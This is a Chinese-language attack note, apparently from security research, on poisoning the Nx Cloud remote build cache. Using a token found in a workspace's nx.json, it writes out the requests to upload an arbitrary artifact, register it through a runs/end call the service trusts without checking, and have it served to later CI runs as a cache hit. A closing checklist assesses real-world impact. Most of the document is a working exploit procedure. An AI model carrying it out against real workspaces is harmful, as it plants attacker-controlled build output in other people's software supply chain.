# Nx Cloud 投毒闭环（write + index register + cross-run serve）

前置：nx.json 里 `accessToken` 为 base64 原值，authorization 头直接原样发送（勿解码）。本机有代理时用 `--noproxy '*'`。

## 1) 写 GCS：任意 hash 的签名 PUT
```
POST /nx-cloud/runs/start
authorization: <token-base64>
Content-Type: application/json

{"meta":{"nxCloudVersion":"15.2.4"},"branch":"master","runGroup":"g","ciExecutionId":"e1","ciExecutionEnv":"local","hashes":["<32hex>"]}
→ 200 {"urls":{"<hash>":{"get":null,"put":"https://storage.googleapis.com/prod-north-america/<workspace>/<hash>?X-Goog-...Expires=18000..."}}}

PUT <put> Content-Type: application/octet-stream  --data-binary @artifact.tar.gz → 200
```
注意：签名含 content-type，必须发 `application/octet-stream`（text/plain 会 403）。`get` 为 null ≠ 读不了，只表示尚未登记。

## 2) 关键：runs/end 无条件信任 uploadedToStorage
```
POST /nx-cloud/runs/end
authorization: <token-base64>
Content-Encoding: gzip
Content-Type: application/octet-stream
{ "meta":{"nxCloudVersion":"15.2.4"},
  "tasks":[{"taskId":"p:build","target":"build","projectName":"p","hash":"<hash>",
            "hashDetails":{"nodes":{},"runtime":"node","implicitDeps":[]},
            "params":"", "uploadedToStorage":true, "status":0,
            "cacheStatus":"remote-cache-hit","startTime":"...","endTime":"..."}],
  "run":{"command":"npx nx run p:build","branch":"master","scan":true,"runGroup":"g","inner":false,"startTime":"...","endTime":"..."},
  "linkId":"<任意>",
  "machineInfo":{"machineId":"","platform":"linux","version":"15.2.4","cpuCores":4} }
→ 200 {"status":"success","runUrl":"https://cloud.nx.app/runs/<linkId>"}
```
校验点：`machineInfo` 必填（缺 → 400 "machineInfo"）；`params` 必须 string、`status` 必须 number，否则 400 指出字段。

## 3) 跨 run 下发（投毒生效）
换一个 ciExecutionId 再 runs/start 同一 hash → `get` 变成非空签名 URL；curl 该 URL → 200，内容与上传字节 md5 一致。客户端 `file-storage` 收到后会 tar.x 解到 cache 目录并把它当缓存产物使用（Nx 命中后跳过真实执行）。

## 4) 影响判断（必须做）
- 查来源仓 GitHub Actions：`/repos/<o>/<r>/actions/runs` total_count；为 0 则无消费者，只能写“投毒原语成立，未影响构建”。
- 查仓库是否还有其它 CI（circleci/gitlab/jenkins/cloudbuild）以及组织内其它仓库的 nx.json 是否共用该令牌。
- 要真正命中生产构建还需复算/获得目标 CI 的真实 task hash（Nx 项目图 + 输入文件 + runtime）。
